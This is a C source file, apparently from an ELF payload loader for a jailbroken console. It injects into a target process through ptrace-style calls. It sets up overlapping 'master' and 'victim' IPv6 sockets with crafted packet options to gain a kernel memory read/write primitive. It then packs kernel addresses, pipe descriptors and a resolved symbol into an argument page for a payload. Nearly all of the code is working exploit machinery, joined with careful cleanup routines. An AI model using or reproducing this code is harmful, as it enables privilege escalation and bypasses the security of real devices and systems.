/* SPDX-License-Identifier: GPL-3.0-or-later */
/* Caller owns every acquired remote resource until renderer handoff. */
void
elfldr_payload_release(pid_t pid, elfldr_payload_resources* r) {
  if(pt_regs_dirty()) {
    puts("payload args: unsafe target state; retaining resources");
    return;
  }
  int* descriptors[] = {&r->pipe1, &r->pipe0, &r->victim, &r->master};
  for(unsigned i = 0; i < sizeof(descriptors)/sizeof(descriptors[0]); ++i) {
    if(pt_regs_dirty()) return;
    if(*descriptors[i] >= 0) {
      if(pt_close_cleanup(pid, *descriptors[i])) puts("payload args: close failed; retaining descriptor");
      else *descriptors[i] = -1;
    }
  }
  if(r->pipe_unknown) {
    puts("payload args: unknown pipe descriptors; retaining args page");
  } else if(r->page > 0 && !pt_regs_dirty()) {
    if(pt_munmap_cleanup(pid, r->page, PAGE_SIZE)) puts("payload args: unmap failed");
    else r->page = 0;
  }
}

static intptr_t
elfldr_payload_args_owned(pid_t pid, elfldr_payload_resources* owned) {
  int victim_sock = -1, master_sock = -1, pipes[2] = {-1, -1};
  intptr_t buf = 0;
  intptr_t args, rwpipe, rwpair, kpipe_addr, payloadout, getpid;
  *owned = (elfldr_payload_resources){0, -1, -1, -1, -1, 0};

  pt_call_result res = {0, -1};
  if(pt_mmap_ex(pid, 0, PAGE_SIZE, PROT_READ | PROT_WRITE,
                MAP_ANONYMOUS | MAP_PRIVATE, -1, 0, &res) != 0 ||
     !res.completed || res.value <= 0) {
    if(res.completed && res.value > 0) {
      owned->page = (intptr_t)res.value;
      goto fail;
    }
    pt_perror(pid, "pt_mmap");
    return 0;
  }
  buf = (intptr_t)res.value;

  owned->page = buf;
  if(pt_socket_ex(pid, AF_INET6, SOCK_DGRAM, IPPROTO_UDP, &res) != 0 ||
     !res.completed || res.value < 0) {
    if(res.completed && res.value >= 0) owned->master = (int)res.value;
    else pt_perror(pid, "pt_socket");
    goto fail;
  }
  master_sock = (int)res.value;

  owned->master = master_sock;
  if(pt_setint(pid, buf+0x00, 20)) goto fail;
  if(pt_setint(pid, buf+0x04, IPPROTO_IPV6)) goto fail;
  if(pt_setint(pid, buf+0x08, IPV6_TCLASS)) goto fail;
  if(pt_setint(pid, buf+0x0c, 0)) goto fail;
  if(pt_setint(pid, buf+0x10, 0)) goto fail;
  if(pt_setint(pid, buf+0x14, 0)) goto fail;
  if(pt_setsockopt(pid, master_sock, IPPROTO_IPV6, IPV6_2292PKTOPTIONS, buf, 24)) {
    pt_perror(pid, "pt_setsockopt");
    goto fail;
  }

  if(pt_socket_ex(pid, AF_INET6, SOCK_DGRAM, IPPROTO_UDP, &res) != 0 ||
     !res.completed || res.value < 0) {
    if(res.completed && res.value >= 0) owned->victim = (int)res.value;
    else pt_perror(pid, "pt_socket");
    goto fail;
  }
  victim_sock = (int)res.value;

  owned->victim = victim_sock;
  if(pt_setint(pid, buf+0x00, 0)) goto fail;
  if(pt_setint(pid, buf+0x04, 0)) goto fail;
  if(pt_setint(pid, buf+0x08, 0)) goto fail;
  if(pt_setint(pid, buf+0x0c, 0)) goto fail;
  if(pt_setint(pid, buf+0x10, 0)) goto fail;
  if(pt_setsockopt(pid, victim_sock, IPPROTO_IPV6, IPV6_PKTINFO, buf, 20)) {
    pt_perror(pid, "pt_setsockopt");
    goto fail;
  }

  if(kernel_overlap_sockets(pid, master_sock, victim_sock)) {
    puts("kernel_overlap_sockets failed");
    goto fail;
  }

  if(pt_pipe_ex(pid, buf, &res) != 0 || !res.completed || res.value != 0) {
    if(res.completed && res.value == 0) {
      owned->pipe_unknown = 1;
      if(!pt_regs_dirty() && pt_copyout(pid, buf, pipes, sizeof(pipes)) == 0) {
        owned->pipe_unknown = 0;
        owned->pipe0 = pipes[0];
        owned->pipe1 = pipes[1];
      }
    } else {
      pt_perror(pid, "pt_pipe");
    }
    goto fail;
  }
  owned->pipe_unknown = 1;
  if(pt_copyout(pid, buf, pipes, sizeof(pipes))) {
    /* Pipe succeeded but descriptor identities are unknown. Keep its page for
     * diagnosis; do not guess descriptors or claim complete cleanup. */
    puts("payload args: pipe readback failed; retaining unknown pipe descriptors");
    goto fail;
  }
  owned->pipe_unknown = 0;
  owned->pipe0 = pipes[0];
  owned->pipe1 = pipes[1];

  args       = buf;
  rwpipe     = buf + 0x100;
  rwpair     = buf + 0x200;
  kpipe_addr = kernel_get_proc_file(pid, pipes[0]);
  payloadout = buf + 0x300;
  getpid      = pt_resolve(pid, "HoLVWNanBBc");

  if(!kpipe_addr || !getpid) goto fail;
  if(pt_setlong(pid, args + 0x00, getpid)) goto fail;
  if(pt_setlong(pid, args + 0x08, rwpipe)) goto fail;
  if(pt_setlong(pid, args + 0x10, rwpair)) goto fail;
  if(pt_setlong(pid, args + 0x18, kpipe_addr)) goto fail;
  if(pt_setlong(pid, args + 0x20, KERNEL_ADDRESS_DATA_BASE)) goto fail;
  if(pt_setlong(pid, args + 0x28, payloadout)) goto fail;
  if(pt_setint(pid, rwpipe + 0, pipes[0])) goto fail;
  if(pt_setint(pid, rwpipe + 4, pipes[1])) goto fail;
  if(pt_setint(pid, rwpair + 0, master_sock)) goto fail;
  if(pt_setint(pid, rwpair + 4, victim_sock)) goto fail;
  if(pt_setint(pid, payloadout, 0)) goto fail;

  return args;

fail:
  elfldr_payload_release(pid, owned);
  return 0;
}

